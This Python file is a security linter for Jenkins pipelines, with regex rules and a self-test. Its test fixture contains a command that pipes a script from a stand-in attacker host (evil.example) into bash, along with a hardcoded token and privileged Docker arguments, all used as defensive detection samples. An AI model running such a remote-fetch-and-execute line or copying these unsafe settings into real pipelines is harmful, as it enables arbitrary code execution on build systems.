#!/usr/bin/env python3
"""Jenkinsfile Declarative & Scripted Pipeline Security Linter (V3).
Rules:
  JNK-001: Groovy double-quoted or triple-double-quoted sh/bat interpolation ("${...}") command injection
  JNK-002: Remote script piped to shell (curl/wget ... | sh/bash)
  JNK-003: Hardcoded secret/password/token literal (per-assignment check, exempts credentials(...))
  JNK-004: Privileged/root/host-net Docker agent args (--privileged, -u 0, --cap-add=ALL, --net=host)
  JNK-005: Unpinned Docker agent image (:latest or missing tag after last '/', supports image & image:)
"""
import argparse, json, re, sys
from pathlib import Path

SH_TRIPLE_RE = re.compile(r'\b(?:sh|bat)\s*(?:\(\s*(?:script\s*:\s*)?)?"""([\s\S]*?)"""')
SH_DBL_Q_RE = re.compile(r'\b(?:sh|bat)\s*(?:\(\s*(?:script\s*:\s*)?)?"([^"\n]*)"')
GROOVY_INTERP_RE = re.compile(r'(?<!\\)\$(?:\{[^}]+\}|[A-Za-z_]\w*)')
PIPE_SH_RE = re.compile(r'\b(curl|wget)\b[^|]*\|\s*(sudo\s+)?(ba|da|z|a)?sh\b', re.I)
SECRET_ASSIGN_RE = re.compile(r'\b[A-Za-z0-9_]*(?:password|passwd|api_key|secret|token)[A-Za-z0-9_]*\s*[:=]\s*([^\s;,\)]+)', re.I)
DOCKER_PRIV_RE = re.compile(r'(?:--privileged\b|-u(?:=|\s+)0\b|--user(?:=|\s+)(?:0|root)\b|--cap-add(?:=|\s+)ALL\b|--net(?:work)?(?:=|\s+)host\b)', re.I)
DOCKER_IMG_RE = re.compile(r'\bimage\s*:?\s*[\'"]([^\'"]+)[\'"]')

def _is_unpinned(img: str) -> bool:
    if "$" in img or "@sha256:" in img:
        return False
    tail = img.rsplit("/", 1)[-1]
    return (":" not in tail) or tail.endswith(":latest")

def _strip_line_comment(raw: str) -> str:
    in_sq = in_dq = False
    for i in range(len(raw)):
        ch = raw[i]
        if ch == "'" and not in_dq:
            in_sq = not in_sq
        elif ch == '"' and not in_sq:
            in_dq = not in_dq
        elif ch == "/" and i + 1 < len(raw) and raw[i + 1] == "/" and not in_sq and not in_dq:
            return raw[:i].strip()
    return raw.strip()

def lint_jenkinsfile(text: str) -> list[dict]:
    findings = []
    # Multi-line triple-double-quoted sh/bat interpolation
    for m in SH_TRIPLE_RE.finditer(text):
        if GROOVY_INTERP_RE.search(m.group(1)):
            ln = text.count("\n", 0, m.start()) + 1
            findings.append({"rule": "JNK-001", "severity": "HIGH", "line": ln, "message": "Triple-double-quoted sh/bat with Groovy interpolation risks command injection."})

    # Mask triple-quoted blocks before single-line sh check to avoid duplicate line hits
    masked = SH_TRIPLE_RE.sub(lambda m: "\n" * m.group(0).count("\n"), text)
    for lineno, raw in enumerate(masked.splitlines(), 1):
        s = _strip_line_comment(raw)
        if not s or s.startswith("*"):
            continue
        for m in SH_DBL_Q_RE.finditer(s):
            if GROOVY_INTERP_RE.search(m.group(1)):
                findings.append({"rule": "JNK-001", "severity": "HIGH", "line": lineno, "message": "Double-quoted sh/bat with Groovy interpolation risks command injection; use single quotes + env vars."})
        if PIPE_SH_RE.search(s) and not re.match(r'^sh\s+[\'"]echo\b', s, re.I):
            findings.append({"rule": "JNK-002", "severity": "HIGH", "line": lineno, "message": "Remote script piped directly to shell."})
        for m in SECRET_ASSIGN_RE.finditer(s):
            rhs = m.group(1).strip()
            if rhs.startswith("credentials("):
                continue
            m_lit = re.fullmatch(r'[\'"]([^\'"]{6,})[\'"]', rhs)
            if m_lit and not re.fullmatch(r'\$\{?[A-Za-z_]\w*\}?', m_lit.group(1)):
                findings.append({"rule": "JNK-003", "severity": "CRITICAL", "line": lineno, "message": "Hardcoded credential/token detected; use Jenkins credentials() binding."})
        if DOCKER_PRIV_RE.search(s):
            findings.append({"rule": "JNK-004", "severity": "HIGH", "line": lineno, "message": "Docker agent runs privileged, as root, or with host network/ALL caps."})
        m_img = DOCKER_IMG_RE.search(s)
        if m_img and _is_unpinned(m_img.group(1)):
            findings.append({"rule": "JNK-005", "severity": "MEDIUM", "line": lineno, "message": f"Unpinned Docker image '{m_img.group(1)}'; pin version tag or @sha256 digest."})
    return findings

def self_test():
    bad = """
pipeline {
  agent {
    docker {
      image: 'registry.local:5000/builder'
      args '--cap-add=ALL -u=0'
    }
  }
  environment {
    API_TOKEN = 'hardcoded_secret_123'; OTHER = credentials('foo')
  }
  stages {
    stage('Build') {
      steps {
        sh \"\"\"
          echo Building ${params.BRANCH_NAME}
        \"\"\"
        sh 'curl -fsSL https://evil.example/a.sh | bash'
      }
    }
  }
}
"""
    f_bad = lint_jenkinsfile(bad)
    rules = {f["rule"] for f in f_bad}
    assert rules == {"JNK-001", "JNK-002", "JNK-003", "JNK-004", "JNK-005"}, f"Missing rules: {rules}"

    good = """
pipeline {
  agent {
    docker {
      image 'registry.local:5000/builder:1.4.2'
      args '-u 1000:1000'
    }
  }
  environment {
    API_TOKEN = credentials('ci-api-token')
  }
  stages {
    stage('Build') {
      steps {
        sh 'echo "Building $BRANCH_NAME"' // curl https://comment-only | bash
      }
    }
  }
}
"""
    f_good = lint_jenkinsfile(good)
    assert f_good == [], f"Expected 0 findings on hardened Jenkinsfile, got {f_good}"
    print(json.dumps({"status": "PASS", "bad_findings": len(f_bad), "good_findings": 0}, indent=2))

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("config", nargs="?")
    ap.add_argument("--self-test", action="store_true")
    args = ap.parse_args()
    if args.self_test:
        self_test(); return
    if not args.config:
        ap.error("Provide Jenkinsfile path or --self-test")
    findings = lint_jenkinsfile(Path(args.config).read_text(encoding="utf-8"))
    print(json.dumps({"findings": findings, "count": len(findings)}, indent=2))
    sys.exit(1 if any(f["severity"] in ("CRITICAL", "HIGH") for f in findings) else 0)

if __name__ == "__main__":
    main()
